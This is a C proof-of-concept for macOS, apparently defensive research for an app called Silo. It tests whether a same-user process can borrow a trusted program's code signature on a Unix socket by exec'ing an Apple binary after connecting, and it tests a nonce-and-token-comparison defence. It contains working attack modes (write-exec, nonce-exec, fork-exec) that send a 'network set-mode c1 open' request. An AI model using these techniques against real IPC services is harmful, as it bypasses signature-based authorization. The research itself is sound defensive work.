// Probe 1b: can a program of the same user borrow a trusted program's signature on a Unix socket?
//
// LOCAL_PEERTOKEN gives the audit token of the process that last used the peer socket, as that
// process is when the server asks. A client that writes its request and then execs a trusted
// program is seen as that program. This probe shows it, and tests a defence:
//
//   plain     : read the request, then check the peer's signature (the usual order).
//   challenge : check the peer's signature (token T1) before sending a nonce; the request must carry
//               the nonce; after reading it, the token (T2) must be byte-identical to T1.
//
// The trusted signature stands in for Silo.app's; here it is `anchor apple`, so an Apple program
// (/bin/sleep, python3) plays the trusted one and this binary (ad-hoc) plays the attacker.
//
// Build: clang -O2 -o p1_challenge p1_challenge.c -lbsm -framework Security -framework CoreFoundation
// Use:   p1_challenge serve <sock> plain|challenge <count> <requirement>
//        p1_challenge attack <sock> write-exec|fork-exec|nonce-exec
#include <CoreFoundation/CoreFoundation.h>
#include <Security/Security.h>
#include <bsm/libbsm.h>
#include <errno.h>
#include <mach/mach.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <unistd.h>

static OSStatus check(const audit_token_t *tok, SecRequirementRef req, char *ident, size_t len) {
    CFDataRef td = CFDataCreate(NULL, (const UInt8 *)tok, sizeof *tok);
    const void *k[] = {kSecGuestAttributeAudit}, *v[] = {td};
    CFDictionaryRef a = CFDictionaryCreate(NULL, k, v, 1, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    SecCodeRef code = NULL;
    CFDictionaryRef info = NULL;
    OSStatus st = SecCodeCopyGuestWithAttributes(NULL, a, kSecCSDefaultFlags, &code);
    snprintf(ident, len, "(no code: %d)", (int)st);
    if (!st && !SecCodeCopySigningInformation(code, kSecCSSigningInformation, &info) && info) {
        CFStringRef s = CFDictionaryGetValue(info, kSecCodeInfoIdentifier);
        if (s) CFStringGetCString(s, ident, len, kCFStringEncodingUTF8);
    }
    if (!st) st = SecCodeCheckValidity(code, kSecCSDefaultFlags, req);
    if (info) CFRelease(info);
    if (code) CFRelease(code);
    CFRelease(a);
    CFRelease(td);
    return st;
}

static int peer_token(int fd, audit_token_t *t) {
    socklen_t l = sizeof *t;
    memset(t, 0, sizeof *t);
    return getsockopt(fd, SOL_LOCAL, LOCAL_PEERTOKEN, t, &l) ? errno : 0;
}

static ssize_t read_line(int fd, char *b, size_t n) {
    size_t i = 0;
    while (i + 1 < n) {
        ssize_t r = read(fd, b + i, 1);
        if (r <= 0) break;
        if (b[i++] == '\n') break;
    }
    b[i] = 0;
    return i;
}

static int serve(const char *path, int challenge, int count, const char *rtext) {
    signal(SIGPIPE, SIG_IGN);
    SecRequirementRef req;
    CFStringRef rs = CFStringCreateWithCString(NULL, rtext, kCFStringEncodingUTF8);
    if (SecRequirementCreateWithString(rs, kSecCSDefaultFlags, &req)) return 1;
    struct sockaddr_un a = {.sun_family = AF_UNIX};
    strlcpy(a.sun_path, path, sizeof a.sun_path);
    unlink(path);
    int lfd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (bind(lfd, (struct sockaddr *)&a, sizeof a) || listen(lfd, 16)) { perror("listen"); return 1; }
    printf("ready (%s, trusted = %s)\n", challenge ? "challenge" : "plain", rtext);
    fflush(stdout);
    for (int i = 0; i < count; i++) {
        int fd = accept(lfd, NULL, NULL);
        char who[256], req_line[256] = {0};
        audit_token_t t1, t2;
        if (!challenge) {
            read_line(fd, req_line, sizeof req_line);
            usleep(50 * 1000);  // the engine's work between reading a frame and checking it
            int e = peer_token(fd, &t1);
            OSStatus s = e ? -1 : check(&t1, req, who, sizeof who);
            printf("conn %d plain: request=\"%.*s\" peer=%s pidversion=%d -> %s\n", i, (int)strcspn(req_line, "\n"),
                   req_line, e ? strerror(e) : who, audit_token_to_pidversion(t1), s == 0 ? "ACCEPTED" : "refused");
        } else {
            // T1_DELAY_MS forces the worst timing: the connecting pid has already exec'd a trusted program.
            if (getenv("T1_DELAY_MS")) usleep(atoi(getenv("T1_DELAY_MS")) * 1000);
            int e = peer_token(fd, &t1);
            OSStatus s = e ? -1 : check(&t1, req, who, sizeof who);
            if (s) {
                printf("conn %d challenge: T1 peer=%s pidversion=%d -> refused before the nonce\n", i,
                       e ? strerror(e) : who, audit_token_to_pidversion(t1));
                write(fd, "denied\n", 7);
            } else {
                char nonce[32];
                snprintf(nonce, sizeof nonce, "N%08x%08x\n", arc4random(), arc4random());
                write(fd, nonce, strlen(nonce));
                read_line(fd, req_line, sizeof req_line);
                int e2 = peer_token(fd, &t2);
                int same = !e2 && memcmp(&t1, &t2, sizeof t1) == 0;
                int has_nonce = strncmp(req_line, nonce, strlen(nonce) - 1) == 0;
                char who2[256] = "-";
                if (!e2) check(&t2, req, who2, sizeof who2);
                printf("conn %d challenge: T1 peer=%s pid=%d/v%d; T2 peer=%s pid=%d/v%d; nonce %s -> %s\n", i, who,
                       audit_token_to_pid(t1), audit_token_to_pidversion(t1), e2 ? strerror(e2) : who2,
                       audit_token_to_pid(t2), audit_token_to_pidversion(t2), has_nonce ? "ok" : "missing",
                       same && has_nonce ? "ACCEPTED" : "refused (token changed or no nonce)");
                write(fd, same && has_nonce ? "ok\n" : "denied\n", same && has_nonce ? 3 : 7);
            }
        }
        fflush(stdout);
        close(fd);
    }
    unlink(path);
    return 0;
}

static void my_token(const char *who) {
    audit_token_t t;
    mach_msg_type_number_t n = TASK_AUDIT_TOKEN_COUNT;
    task_info(mach_task_self(), TASK_AUDIT_TOKEN, (task_info_t)&t, &n);
    fprintf(stderr, "  [%s pid=%d pidversion=%d before exec]\n", who, audit_token_to_pid(t), audit_token_to_pidversion(t));
}

static void exec_trusted(void) {
    char *argv[] = {"sleep", "2", NULL};
    execv("/bin/sleep", argv);
    _exit(127);
}

static int attack(const char *path, const char *mode) {
    struct sockaddr_un a = {.sun_family = AF_UNIX};
    strlcpy(a.sun_path, path, sizeof a.sun_path);
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (connect(fd, (struct sockaddr *)&a, sizeof a)) { perror("connect"); return 1; }
    if (!strcmp(mode, "write-exec")) {
        // Plain protocol: write the request, then become an Apple program on the same pid.
        write(fd, "network set-mode c1 open\n", 25);
        my_token("attacker");
        exec_trusted();
    }
    if (!strcmp(mode, "nonce-exec")) {
        // Challenge protocol: wait for the nonce, answer, then become an Apple program.
        char n[64];
        read_line(fd, n, sizeof n);
        if (!strncmp(n, "denied", 6)) { fprintf(stderr, "  [attacker: denied before any request]\n"); return 0; }
        n[strcspn(n, "\n")] = 0;
        dprintf(fd, "%s network set-mode c1 open\n", n);
        exec_trusted();
    }
    if (!strcmp(mode, "fork-exec")) {
        // Challenge protocol: the connecting pid becomes an Apple program at once, so T1 passes;
        // a forked child that kept the socket answers the nonce and sends the request.
        pid_t c = fork();
        if (c > 0) exec_trusted();
        usleep(600 * 1000);  // touch the socket only after the server has read T1
        char n[64];
        read_line(fd, n, sizeof n);
        if (!strncmp(n, "denied", 6)) { fprintf(stderr, "  [child: denied]\n"); return 0; }
        n[strcspn(n, "\n")] = 0;
        dprintf(fd, "%s network set-mode c1 open\n", n);
        char r[16] = {0};
        read(fd, r, sizeof r - 1);
        fprintf(stderr, "  [child got: %s]\n", r);
        return 0;
    }
    return 2;
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IOLBF, 0);
    if (argc == 6 && !strcmp(argv[1], "serve"))
        return serve(argv[2], !strcmp(argv[3], "challenge"), atoi(argv[4]), argv[5]);
    if (argc == 4 && !strcmp(argv[1], "attack")) return attack(argv[2], argv[3]);
    fprintf(stderr, "usage: see the head of the file\n");
    return 2;
}
